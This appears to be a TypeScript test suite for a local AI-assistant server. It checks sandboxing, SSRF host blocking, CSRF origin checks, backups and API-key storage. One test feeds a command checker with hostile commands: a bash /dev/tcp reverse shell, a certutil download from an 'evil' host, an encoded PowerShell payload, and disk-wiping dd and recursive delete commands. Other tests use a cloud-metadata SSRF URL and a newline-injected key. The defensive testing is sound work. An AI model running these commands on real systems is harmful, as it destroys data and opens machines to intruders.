import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';

// Isolate all store/workspace side effects inside a disposable temp directory
const tmpUserDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'vsmart-sec-test-'));
process.env.VSMART_USER_DATA_DIR = tmpUserDataDir;
process.env.VSMART_EMBEDDED_SERVER = '1';
process.env.NODE_ENV = 'test';

const {
  pruneExpiredPendingConfirmations,
  resolveSandboxPath,
  WORKSPACE_ROOT,
  writeStore,
  readStore,
  PENDING_CONFIRMATION_TTL_MS,
} = await import('../server/services/store.ts');
const { isPrivateOrLocalHostname } = await import('../server/services/toolExecutor.ts');
const { checkDangerousCommand } = await import('../server/services/systemDiagnosticsService.ts');
const { isAllowedLocalOrigin } = await import('../server/middleware/security.ts');
const { startServer } = await import('../server.ts');

test.after(() => {
  try {
    fs.rmSync(tmpUserDataDir, { recursive: true, force: true });
  } catch {
    // Ignore cleanup race
  }
});

test('Security: pruneExpiredPendingConfirmations drops stale entries and enforces cap', () => {
  const now = Date.now();
  const entries: Record<string, { id: string; toolName: string; args: Record<string, unknown>; reason: string; impact: string; createdAt: string }> = {
    expired_1: {
      id: 'expired_1',
      toolName: 'delete_file',
      args: {},
      reason: 'test',
      impact: 'test',
      createdAt: new Date(now - PENDING_CONFIRMATION_TTL_MS - 5000).toISOString(),
    },
    invalid_date: {
      id: 'invalid_date',
      toolName: 'delete_file',
      args: {},
      reason: 'test',
      impact: 'test',
      createdAt: 'not-a-date',
    },
  };
  for (let i = 0; i < 60; i++) {
    entries[`fresh_${i}`] = {
      id: `fresh_${i}`,
      toolName: 'delete_file',
      args: {},
      reason: 'test',
      impact: 'test',
      createdAt: new Date(now - i * 1000).toISOString(),
    };
  }

  const pruned = pruneExpiredPendingConfirmations(entries, now);
  assert.equal('expired_1' in pruned, false);
  assert.equal('invalid_date' in pruned, false);
  assert.equal(Object.keys(pruned).length, 50);
  assert.equal('fresh_0' in pruned, true);
  assert.equal('fresh_59' in pruned, false);
});

test('Store: writeStore writes atomically without leaving .tmp files and prunes confirmations', () => {
  const current = readStore();
  current.pendingConfirmations['stale_test'] = {
    id: 'stale_test',
    toolName: 'delete_file',
    args: {},
    reason: 'old',
    impact: 'old',
    createdAt: new Date(Date.now() - PENDING_CONFIRMATION_TTL_MS - 60_000).toISOString(),
  };
  writeStore(current);
  const reloaded = readStore();
  assert.equal('stale_test' in reloaded.pendingConfirmations, false);

  const dataDir = path.join(tmpUserDataDir, 'server', 'data');
  const leftoverTmp = fs.readdirSync(dataDir).filter((f) => f.endsWith('.tmp'));
  assert.deepEqual(leftoverTmp, []);
});

test('Security: resolveSandboxPath blocks symlink escapes outside workspace', () => {
  const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), 'vsmart-outside-'));
  const outsideFile = path.join(outsideDir, 'secret.txt');
  fs.writeFileSync(outsideFile, 'top-secret', 'utf8');
  const linkPath = path.join(WORKSPACE_ROOT, 'escape_link');
  try {
    fs.symlinkSync(outsideDir, linkPath);
    const blockedDir = resolveSandboxPath('escape_link');
    assert.equal(blockedDir.ok, false);
    const blockedFile = resolveSandboxPath('escape_link/secret.txt');
    assert.equal(blockedFile.ok, false);
    const blockedNewFile = resolveSandboxPath('escape_link/nonexistent_new.txt');
    assert.equal(blockedNewFile.ok, false);
  } finally {
    try { fs.unlinkSync(linkPath); } catch { /* ignore */ }
    fs.rmSync(outsideDir, { recursive: true, force: true });
  }
});

test('Security: isPrivateOrLocalHostname blocks IPv6, IPv4-mapped, decimal, hex, octal, and internal hosts', () => {
  const blocked = [
    'localhost',
    'sub.localhost',
    '127.0.0.1',
    '127.0.1.5',
    '::1',
    '[::1]',
    '::ffff:127.0.0.1',
    'fe80::1',
    'fc00::1',
    'fd12:3456::1',
    '10.0.0.1',
    '172.16.0.1',
    '192.168.1.10',
    '169.254.169.254',
    '100.64.0.1',
    '2130706433',
    '0x7f000001',
    '0177.0.0.1',
    'metadata.google.internal',
    'printer.local',
    'api.internal',
  ];
  for (const host of blocked) {
    assert.equal(isPrivateOrLocalHostname(host), true, `Expected ${host} to be blocked`);
  }

  const allowed = ['example.com', 'api.github.com', '8.8.8.8', '172.32.0.1'];
  for (const host of allowed) {
    assert.equal(isPrivateOrLocalHostname(host), false, `Expected ${host} to be allowed`);
  }
});

test('Security: checkDangerousCommand blocks PowerShell obfuscation, certutil, dd, and reverse shells', () => {
  assert.equal(checkDangerousCommand('powershell -EncodedCommand SQBFAFgA').safe, false);
  assert.equal(checkDangerousCommand('iex(New-Object Net.WebClient)').safe, false);
  assert.equal(checkDangerousCommand('Remove-Item -Recurse -Force C:\\Windows').safe, false);
  assert.equal(checkDangerousCommand('certutil -urlcache -split -f http://evil/x.exe').safe, false);
  assert.equal(checkDangerousCommand('chmod -R 777 /').safe, false);
  assert.equal(checkDangerousCommand('dd if=/dev/zero of=/dev/sda').safe, false);
  assert.equal(checkDangerousCommand('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1').safe, false);
  // Safe dev commands remain allowed
  assert.equal(checkDangerousCommand('npm test').safe, true);
  assert.equal(checkDangerousCommand('node --version').safe, true);
});

test('Security: isAllowedLocalOrigin accepts loopback and rejects third-party origins', () => {
  assert.equal(isAllowedLocalOrigin('http://127.0.0.1:3000'), true);
  assert.equal(isAllowedLocalOrigin('http://localhost:5173'), true);
  assert.equal(isAllowedLocalOrigin('https://evil.example.com', '127.0.0.1:3000'), false);
  assert.equal(isAllowedLocalOrigin('not-a-url'), false);
});

test('Server integration: security headers, CSRF origin guard, and modular routes work on loopback', async () => {
  const tmpDist = fs.mkdtempSync(path.join(os.tmpdir(), 'vsmart-dist-test-'));
  fs.writeFileSync(path.join(tmpDist, 'index.html'), '<!doctype html><html><body>OK</body></html>', 'utf8');
  const prevNodeEnv = process.env.NODE_ENV;
  process.env.NODE_ENV = 'production';
  const handle = await startServer({ port: 0, host: '127.0.0.1', distDir: tmpDist });
  try {
    // 1. Health endpoint + security headers
    const healthRes = await fetch(`${handle.url}/api/health`);
    assert.equal(healthRes.status, 200);
    assert.equal(healthRes.headers.get('x-content-type-options'), 'nosniff');
    assert.equal(healthRes.headers.get('x-frame-options'), 'DENY');
    assert.equal(healthRes.headers.get('referrer-policy'), 'no-referrer');
    assert.equal(healthRes.headers.get('x-powered-by'), null);
    const healthJson = (await healthRes.json()) as { ok: boolean };
    assert.equal(healthJson.ok, true);

    // 2. Cross-origin mutating request is rejected with 403
    const csrfRes = await fetch(`${handle.url}/api/memories`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Origin: 'https://attacker.example.com',
      },
      body: JSON.stringify({ key: 'k', value: 'v' }),
    });
    assert.equal(csrfRes.status, 403);

    // 3. Modular route groups respond correctly
    const memRes = await fetch(`${handle.url}/api/memories`);
    assert.equal(memRes.status, 200);
    const projRes = await fetch(`${handle.url}/api/projects`);
    assert.equal(projRes.status, 200);
    const licRes = await fetch(`${handle.url}/api/license/status`);
    assert.equal(licRes.status, 200);
    const sysRes = await fetch(`${handle.url}/api/system/briefing`);
    assert.equal(sysRes.status, 200);

    // 4. Malformed JSON hits globalErrorHandler cleanly without crashing
    const badJsonRes = await fetch(`${handle.url}/api/settings`, {
      method: 'PUT',
      headers: { 'Content-Type': 'application/json' },
      body: '{bad json',
    });
    assert.equal(badJsonRes.status, 400);
    const badJsonBody = (await badJsonRes.json()) as { error?: string };
    assert.equal(typeof badJsonBody.error, 'string');
  } finally {
    process.env.NODE_ENV = prevNodeEnv;
    await new Promise<void>((resolve) => handle.server.close(() => resolve()));
    fs.rmSync(tmpDist, { recursive: true, force: true });
  }
});

test('Modularization: store mtime cache returns clones and invalidates on external disk edits', () => {
  const storePath = path.join(tmpUserDataDir, 'server', 'data', 'vsmart_store.json');
  const first = readStore();
  first.notes.push({
    id: 'mutated_only_in_memory',
    title: 'Should not leak',
    content: 'temp',
    tags: [],
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  });
  const second = readStore();
  assert.equal(
    second.notes.some((n) => n.id === 'mutated_only_in_memory'),
    false,
    'readStore must return isolated clones'
  );

  // Simulate an external edit changing size & content on disk
  const raw = JSON.parse(fs.readFileSync(storePath, 'utf8')) as { notes: Array<Record<string, unknown>> };
  raw.notes.unshift({
    id: 'external_disk_note',
    title: 'External Edit',
    content: 'Updated outside cache',
    tags: ['ext'],
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  });
  fs.writeFileSync(storePath, JSON.stringify(raw, null, 2), 'utf8');
  const third = readStore();
  assert.equal(
    third.notes.some((n) => n.id === 'external_disk_note'),
    true,
    'readStore cache must invalidate on external disk change'
  );
});

test('Modularization: productivityToolHandlers, webToolHandlers SSRF guard, and confirmationMeta work directly', async () => {
  const { productivityToolHandlers } = await import('../server/services/tools/productivityTools.ts');
  const { webToolHandlers } = await import('../server/services/tools/webTools.ts');
  const { buildConfirmationMeta } = await import('../server/services/tools/confirmationMeta.ts');

  const remRes = await productivityToolHandlers.create_reminder({
    toolName: 'create_reminder',
    args: { title: 'Test Reminder', dueAt: new Date(Date.now() + 3600_000).toISOString() },
    startedAt: Date.now(),
  });
  assert.equal(remRes.ok, true);

  const listRes = await productivityToolHandlers.list_reminders({
    toolName: 'list_reminders',
    args: { includeCompleted: false },
    startedAt: Date.now(),
  });
  assert.equal(listRes.ok, true);
  assert.ok(Array.isArray(listRes.data?.reminders));

  const ssrfRes = await webToolHandlers.read_webpage({
    toolName: 'read_webpage',
    args: { url: 'http://169.254.169.254/latest/meta-data/' },
    startedAt: Date.now(),
  });
  assert.equal(ssrfRes.ok, false);
  assert.match(ssrfRes.summary, /Blocked/i);

  const meta = buildConfirmationMeta('delete_file', { filePath: 'Downloads/temp.txt' });
  assert.match(meta.impact, /Downloads\/temp\.txt/);
});

test('UI Modules: analyzeCodingBuildIntent and PanelErrorBoundary render cleanly', async () => {
  const { createElement } = await import('react');
  const { renderToStaticMarkup } = await import('react-dom/server');
  const { analyzeCodingBuildIntent } = await import('../src/constants/appDefaults.ts');
  const { PanelErrorBoundary } = await import('../src/components/PanelErrorBoundary.tsx');

  assert.equal(analyzeCodingBuildIntent('Ek calculator website banao').isNewCodeBuild, true);
  assert.equal(analyzeCodingBuildIntent('create reminder buy milk').isNewCodeBuild, false);
  assert.equal(analyzeCodingBuildIntent('open it in browser').wantsBrowser, true);

  const html = renderToStaticMarkup(
    createElement(PanelErrorBoundary, {
      panelName: 'Test Panel',
      children: createElement('div', null, 'Healthy child'),
    })
  );
  assert.match(html, /Healthy child/);
});

test('Zero-dep htmlText: extracts title, readable text, RSS items, and DuckDuckGo results safely', async () => {
  const {
    extractHtmlTitle,
    stripHtmlToText,
    parseRssItems,
    parseDuckDuckGoResults,
  } = await import('../server/services/tools/htmlText.ts');

  const sampleHtml = `<!doctype html><html><head><title>Hello &amp; Welcome</title><script>alert(1)</script><style>.a{color:red}</style></head><body><!-- comment --><h1>Main &quot;Heading&quot;</h1><p>Body &#x27;text&#x27; here</p></body></html>`;
  assert.equal(extractHtmlTitle(sampleHtml), 'Hello & Welcome');
  const text = stripHtmlToText(sampleHtml);
  assert.match(text, /Main "Heading"/);
  assert.match(text, /Body 'text' here/);
  assert.equal(/alert\(1\)|color:red|comment/.test(text), false);

  const sampleRss = `<rss><channel><item><title><![CDATA[Breaking &amp; News]]></title><link>https://example.com/news</link><source>Example</source><pubDate>Mon, 28 Dec 2026 10:00:00 GMT</pubDate></item></channel></rss>`;
  const rss = parseRssItems(sampleRss, 5);
  assert.equal(rss.length, 1);
  assert.equal(rss[0].title, 'Breaking & News');
  assert.equal(rss[0].link, 'https://example.com/news');
  assert.equal(rss[0].source, 'Example');

  const sampleDdg = `<div class="result"><a class="result__a" href="https://example.org/doc">Doc <b>Title</b></a><a class="result__snippet">Helpful &amp; short snippet.</a></div>`;
  const ddg = parseDuckDuckGoResults(sampleDdg, 5);
  assert.equal(ddg.length, 1);
  assert.equal(ddg[0].title, 'Doc Title');
  assert.equal(ddg[0].href, 'https://example.org/doc');
  assert.equal(ddg[0].snippet, 'Helpful & short snippet.');
});

test('Modularization: fileToolHandlers CRUD and sandbox enforcement work end-to-end', async () => {
  const { fileToolHandlers } = await import('../server/services/tools/fileTools.ts');

  const mkdirRes = await fileToolHandlers.create_folder({
    toolName: 'create_folder',
    args: { folderPath: 'Documents/mod_test' },
    startedAt: Date.now(),
  });
  assert.equal(mkdirRes.ok, true);

  const writeRes = await fileToolHandlers.write_file({
    toolName: 'write_file',
    args: { filePath: 'Documents/mod_test/note.txt', content: 'Hello modular tools!' },
    startedAt: Date.now(),
  });
  assert.equal(writeRes.ok, true);

  const readRes = await fileToolHandlers.read_document({
    toolName: 'read_document',
    args: { filePath: 'Documents/mod_test/note.txt' },
    startedAt: Date.now(),
  });
  assert.equal(readRes.ok, true);
  assert.match(String(readRes.data?.content ?? ''), /Hello modular tools!/);

  const travRes = await fileToolHandlers.write_file({
    toolName: 'write_file',
    args: { filePath: '../escape.txt', content: 'nope' },
    startedAt: Date.now(),
  });
  assert.equal(travRes.ok, false);
});

test('Backup & Restore API: exports clean JSON without secrets and merge-imports new items', async () => {
  const tmpDist = fs.mkdtempSync(path.join(os.tmpdir(), 'vsmart-dist-bak-'));
  fs.writeFileSync(path.join(tmpDist, 'index.html'), '<!doctype html><html><body>OK</body></html>', 'utf8');
  const prevNodeEnv = process.env.NODE_ENV;
  process.env.NODE_ENV = 'production';
  const handle = await startServer({ port: 0, host: '127.0.0.1', distDir: tmpDist });
  try {
    const expRes = await fetch(`${handle.url}/api/backup/export`);
    assert.equal(expRes.status, 200);
    const expJson = (await expRes.json()) as {
      version: number;
      data: Record<string, unknown>;
    };
    assert.equal(expJson.version, 1);
    assert.equal('pendingConfirmations' in expJson.data, false);
    assert.equal('licenseKey' in expJson.data, false);

    const badRes = await fetch(`${handle.url}/api/backup/import`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ nope: true }),
    });
    assert.equal(badRes.status, 400);

    const impRes = await fetch(`${handle.url}/api/backup/import`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        version: 1,
        mode: 'merge',
        data: {
          notes: [
            {
              id: 'note_backup_test_1',
              title: 'Restored Note',
              content: 'Backup content',
              tags: ['backup'],
              createdAt: new Date().toISOString(),
              updatedAt: new Date().toISOString(),
            },
          ],
        },
      }),
    });
    assert.equal(impRes.status, 200);
    const impJson = (await impRes.json()) as { ok: boolean; counts: { notes: number } };
    assert.equal(impJson.ok, true);
    assert.equal(impJson.counts.notes, 1);

    // Re-importing same ID should be deduplicated (0 newly added)
    const dupRes = await fetch(`${handle.url}/api/backup/import`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        version: 1,
        mode: 'merge',
        data: {
          notes: [{ id: 'note_backup_test_1', title: 'Restored Note', content: 'dup', tags: [] }],
        },
      }),
    });
    const dupJson = (await dupRes.json()) as { ok: boolean; counts: { notes: number } };
    assert.equal(dupJson.ok, true);
    assert.equal(dupJson.counts.notes, 0);
  } finally {
    process.env.NODE_ENV = prevNodeEnv;
    await new Promise<void>((resolve) => handle.server.close(() => resolve()));
    fs.rmSync(tmpDist, { recursive: true, force: true });
  }
});

test('Gemini API Key local config service validates, masks, saves atomically, and clears cleanly', async () => {
  const {
    clearGeminiApiKey,
    getGeminiKeyStatus,
    maskGeminiApiKey,
    resolveGeminiEnvFilePath,
    saveGeminiApiKey,
  } = await import('../server/services/geminiKeyConfigService.ts');

  const prevKey = process.env.GEMINI_API_KEY;
  try {
    const { filePath } = resolveGeminiEnvFilePath();
    fs.writeFileSync(filePath, 'OTHER_VAR=keep_me\n', 'utf8');

    // Reject too short or newline-injected keys
    assert.equal(saveGeminiApiKey('short').ok, false);
    assert.equal(saveGeminiApiKey('AIzaSyFakeKey12345\nEVIL=1').ok, false);
    assert.equal(saveGeminiApiKey('AIzaSyFakeKey with spaces').ok, false);

    // Save valid fake test key
    const fakeKey = 'AIzaSyTestKey1234567890abcdWXYZ';
    const saved = saveGeminiApiKey(fakeKey);
    assert.equal(saved.ok, true);
    if (saved.ok) {
      assert.equal(saved.status.configured, true);
      assert.equal(saved.status.source, 'user_env');
      assert.equal(saved.status.maskedKey, maskGeminiApiKey(fakeKey));
      assert.ok(!String(saved.status.maskedKey).includes('1234567890'));
    }

    const diskContent = fs.readFileSync(filePath, 'utf8');
    assert.ok(diskContent.includes('OTHER_VAR=keep_me'));
    assert.ok(diskContent.includes(`GEMINI_API_KEY=${fakeKey}`));
    assert.equal(getGeminiKeyStatus().configured, true);

    // Clear removes only GEMINI_API_KEY while preserving OTHER_VAR
    const cleared = clearGeminiApiKey();
    assert.equal(cleared.configured, false);
    const afterClear = fs.readFileSync(filePath, 'utf8');
    assert.ok(afterClear.includes('OTHER_VAR=keep_me'));
    assert.ok(!afterClear.includes('GEMINI_API_KEY='));
  } finally {
    if (prevKey !== undefined) {
      process.env.GEMINI_API_KEY = prevKey;
    } else {
      delete process.env.GEMINI_API_KEY;
    }
  }
});

